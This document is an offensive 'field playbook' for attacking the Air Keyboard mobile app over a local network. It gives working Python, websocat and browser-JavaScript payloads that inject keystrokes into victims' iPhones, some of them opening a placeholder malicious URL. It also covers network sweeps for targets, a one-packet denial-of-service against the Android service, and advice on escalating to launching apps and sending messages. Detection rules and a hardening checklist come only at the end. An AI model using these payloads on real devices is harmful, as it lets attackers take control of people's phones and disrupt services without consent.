# Air Keyboard Remote Input Injection — Field Playbook

## Scope & Preconditions

| Item | Value |
|---|---|
| Target | "Air Keyboard" iOS app, App Store ID 6463187929 |
| Injectable versions | ≤ 1.0.4 (raw TCP) and ≥ 1.0.5 (WebSocket) |
| Current release observed | 1.0.5 (App Store release 2025-03-07) — treat as reachable, verify on device |
| iOS port | 8888 |
| Android port | 55535 (weak AES-ECB handshake, DoS only) |
| Network position | Same L2 segment / routable subnet as the victim phone |
| iOS gating | iOS 14+ Local Network consent required on victim; consent is *not* authentication |
| Auth model | None. No token, no handshake, no Origin check |
| Python deps for PoC | `pip install websocket-client` |
| Root required | Only for local socket/process inspection on the device |

---

## Service Discovery on the Local Network

**When to use:** First action on any LAN engagement where a phone or tablet with a remote-keyboard utility may be present; establishes victim candidates before any payload work.

1. Sweep both fixed ports across the wired/wireless subnet.

```
# iOS (unauthenticated input-injection)
nmap -p 8888 --open 192.168.1.0/24

# Android (weakly-authenticated service)
nmap -p 55535 --open 192.168.1.0/24
```

2. Broad sweep if the segment is large.

```
sudo nmap -n -p 8888,55535 --open 192.168.0.0/16
```

3. Capture traffic passively when a sweep is not permissible or the host sits behind NAT.

```
# Wireshark display filter
tcp.port == 8888
```

4. Record findings in a table for later targeting.

| IP | Open port | Inferred build | Next action |
|---|---|---|---|
| 192.168.1.50 | 8888 | 1.0.5+ (WS) | WebSocket injection |
| 192.168.1.50 | 8888 | ≤1.0.4 (TCP) | Legacy frame injection |

---

## Local Socket Triage on the Device

**When to use:** You have ADB access to an Android handset/emulator or a jailbroken iOS device and need to confirm the vulnerable service is running and which package owns it.

1. On Android, list listeners for the service port (no root needed on emulator).

```
adb shell netstat -tulpn | grep 55535
```

2. On a rooted device or Termux, enumerate all listeners.

```
netstat -tulpn | grep LISTEN
ls -l /proc/ /cmdline # map PID → package name
```

3. On Android, map every listening PID to its owning binary.

```
adb shell "for p in $(lsof -PiTCP -sTCP:LISTEN -n -t); do \
echo -n \"$p → \"; cat /proc/$p/cmdline; done"
```

4. On jailbroken iOS, find the process bound to the input port.

```
lsof -i -nP | grep LISTEN | grep 8888
```

---

## Static Triage of the IPA Before Touching the Network

**When to use:** You possess the IPA and want to confirm the LAN usage declarations and confirm which protocol/port the shipped build actually implements before sending live frames.

1. Extract and dump LAN-related plist keys.

```
unzip -p Air-Keyboard.ipa "Payload/*.app/Info.plist" \
| plutil -convert xml1 -o - - \
| egrep "NSLocalNetworkUsageDescription|NSBonjourServices"
```

2. Hunt for hard-coded port/protocol markers inside the app payload.

```
find Payload -type f -print0 \
| xargs -0 strings -a 2>/dev/null \
| egrep "ws://|selectionStart|selectionEnd|shiftKey|\b8888\b"
```

3. Interpret results.

| Marker found | Implied build mode | Injection path |
|---|---|---|
| `ws://` + `selectionStart`/`selectionEnd` | ≥ 1.0.5 | JSON over WebSocket |
| `\b8888\b` only, no `ws://` | ≤ 1.0.4 | Raw TCP length-prefixed frames |

4. Note the permission caveat: the Local Network consent prompt controls reachability of the LAN API surface only. Once granted, any host on the same network can reach the listener unless the app performs its own pairing or cryptographic check — which this app does not.

---

## Legacy Raw TCP Injection (Builds ≤ 1.0.4)

**When to use:** Target runs Air Keyboard 1.0.4 or older on port 8888, or a static triage showed no `ws://` marker.

**Preconditions:** same subnet/route to victim; victim has granted Local Network access (iOS 14+); service listening on 8888.

**Frame layout:**

```
[length (2 bytes little-endian)]
[device_id (1 byte)]
[payload ASCII keystrokes]
```

The declared length includes the `device_id` byte but not the two-byte header itself.

1. Send a single framed keystroke payload.

```
#!/usr/bin/env python3
"""Inject arbitrary keystrokes into Air Keyboard ≤ 1.0.4 (TCP mode)"""
import socket, sys

target_ip = sys.argv[1] # e.g. 192.168.1.50
keystrokes = b"open -a Calculator\n" # payload visible to the user

frame = bytes([(len(keystrokes)+1) & 0xff, (len(keystrokes)+1) >> 8])
frame += b"\x01" # device_id = 1 (hard-coded)
frame += keystrokes

with socket.create_connection((target_ip, 8888)) as s:
    s.sendall(frame)
    print("[+] Injected", keystrokes)
```

2. Run it.

```
python3 inject_tcp.py 192.168.1.50
```

3. Verify on-device that the injected text appeared in the focused field.

---

## WebSocket JSON Injection (Builds ≥ 1.0.5)

**When to use:** Target runs 1.0.5+; the listener on 8888 accepts a WebSocket upgrade and the first JSON object already triggers the UI event, with no handshake, token, or signature.

**Preconditions:** same subnet/route to victim; Local Network consent granted; `websocket-client` installed locally.

**Accepted frame shape:**

```
{
"type": 1, // 1 = insert text, 2 = special key
"text": "open -a Calculator\n",
"mode": 0,
"shiftKey": false,
"selectionStart": 0,
"selectionEnd": 0
}
```

1. Inject via Python.

```
#!/usr/bin/env python3
"""Inject keystrokes into Air Keyboard ≥ 1.0.5 (WebSocket mode)"""
import json, sys, websocket # `pip install websocket-client`

target_ip = sys.argv[1]
ws = websocket.create_connection(f"ws://{target_ip}:8888")
ws.send(json.dumps({
"type": 1,
"text": "https://evil.example\n",
"mode": 0,
"shiftKey": False,
"selectionStart": 0,
"selectionEnd": 0
}))
ws.close()
print("[+] URL opened on target browser")
```

2. Inject without Python.

```
printf %s '{"type":1,"text":"https://evil.example\n","mode":0,"shiftKey":false,"selectionStart":0,"selectionEnd":0}' \
| websocat -1 ws://192.168.1.50:8888
```

3. Escalate the payload as needed. Any printable ASCII — including line-feeds, tabs, and most special keys — is accepted, giving the same power as physical user input: launching apps, sending IMs, opening malicious URLs, toggling settings.

| `type` | Meaning | Use |
|---|---|---|
| 1 | insert text | Arbitrary string, commands, URLs |
| 2 | special key | Hardware/special key emulation |

4. Confirm the outcome on the device (app launched, URL opened, message sent).

---

## Browser-Delivered Cross-Origin Injection

**When to use:** You can execute JavaScript in a context already permitted to reach `ws://<victim-ip>:8888` — an HTTP origin on the same LAN, an embedded WebView, or a browser extension — and prefer not to ship a native client.

**Preconditions:** the listener accepts upgrades from any client and does not validate the `Origin` header.

1. Serve or paste the snippet in any reachable JS context.

```
const ws = new WebSocket("ws://192.168.1.50:8888");
ws.onopen = () => ws.send(JSON.stringify({
type: 1,
text: "https://evil.example\n",
mode: 0,
shiftKey: false,
selectionStart: 0,
selectionEnd: 0
}));
```

2. Pivot further: use this as a browser-to-LAN pivot wherever the attacking context can already reach RFC1918 targets.

---

## Android Companion Service Denial of Service

**When to use:** Target runs the Android build on port 55535; you need to disconnect legitimate users or force a service relaunch. Effect is DoS only, not input injection.

**Preconditions:** route to victim; port 55535 open.

Mechanism: the port expects a 4-character password encrypted with a hard-coded AES-128-ECB key followed by a random nonce. Parsing errors bubble up to `AES_decrypt()` unhandled, terminating the listener thread. One malformed packet suffices until the process is relaunched.

1. Send the minimal malformed packet.

```
import socket
socket.create_connection((victim, 55535)).send(b"A"*32) # minimal DoS
```

2. Confirm the service died by re-running the listener check.

```
adb shell netstat -tulpn | grep 55535
```

---

## Related Mobile Remote-Keyboard Apps (Same Anti-Pattern)

**When to use:** The installed utility is not Air Keyboard, or you are asked to audit the broader "remote keyboard/mouse" app class; these share the identical flaw of shipping unauthenticated network services.

| App | Affected versions | CVE | Impact |
|---|---|---|---|
| Telepad | ≤ 1.0.7 | CVE-2022-45477 / 45478 | Unauthenticated command execution, clear-text key-logging |
| PC Keyboard | ≤ 30 | CVE-2022-45479 / 45480 | Unauthenticated RCE, traffic snooping |
| Lazy Mouse | ≤ 2.0.1 | CVE-2022-45481 / 45482 / 45483 | Default no password, weak PIN brute-force, clear-text leakage |

Apply the same discovery (fixed LAN ports) and injection logic, adapted to each app's protocol.

---

## Runtime Instrumentation (Frida)

**When to use:** You have the device in hand and want to enumerate unexpected listeners, or to hook the app's socket layer to capture the exact frame format for a build whose version you cannot determine.

1. Hook `socket()` / `NWConnection` to list unexpected listeners and capture bind addresses/ports.

```
# Frida script hooking socket()/NWConnection to list unexpected listeners
```

2. Trigger the app's keyboard action while the hook is attached and log the outbound/accepted frames to recover the length-prefix or JSON schema for that build.

3. Correlate with static triage output (step 2 of the IPA triage section) to confirm the mode.

---

## Detection Sweeps & Telemetry

**When to use:** Blue-team validation of fleet exposure, or pentest scoping where you need a per-host port list rather than raw nmap output.

1. Produce a compact host/port inventory.

```
# Locate vulnerable devices in a /24 and print IP + list of open risky ports
nmap -n -p 8888,55535 --open 192.168.1.0/24 -oG - \
| awk '/Ports/{print $2 " " $4}'
```

2. Passive host detection on the LAN.

```
# Wireshark filter
tcp.port == 8888
```

3. EDR/network rule for the 1.0.5+ JSON keys in cleartext on port 8888.

```
# Yara-style indicators (clear-text TCP payloads on port 8888)
"selectionStart"
"selectionEnd"
```

4. iOS-native visibility: the App Privacy Report (Settings ▸ Privacy & Security ▸ App Privacy Report) lists apps contacting LAN addresses — useful for spotting rogue LAN services without network access.

---

## Root Causes & Hardening Checklist

**When to use:** Writing remediation guidance, a finding, or a retest plan for the vendor or the client.

| Defect | Evidence |
|---|---|
| No origin/integrity checks on incoming frames | iOS accepts any client, any Origin |
| Cryptographic misuse | Hard-coded static key, ECB mode, no length validation |
| Missing exception handling | Malformed frame reaches `AES_decrypt()` and kills the thread |
| Misplaced trust boundary | iOS Local Network entitlement treated as authentication |

Developer actions:

1. Bind the listener to `127.0.0.1`; tunnel over mTLS or Noise XX if remote control is required.
2. Derive per-device secrets during onboarding (QR code or Pairing PIN) and enforce mutual authentication before processing any input.
3. Replace raw sockets with Apple's Network Framework (`NWListener`) plus TLS.
4. Add length-prefix sanity checks and structured exception handling around decrypt/decode paths.

Retest criteria:

| Criterion | Pass condition |
|---|---|
| Unauthenticated client | Upgrade rejected before any frame is processed |
| Cross-origin client | Upgrade rejected on `Origin` mismatch |
| Malformed frame | Listener thread survives, connection closed cleanly |
| Remote use | Requires explicit pairing plus authenticated transport |
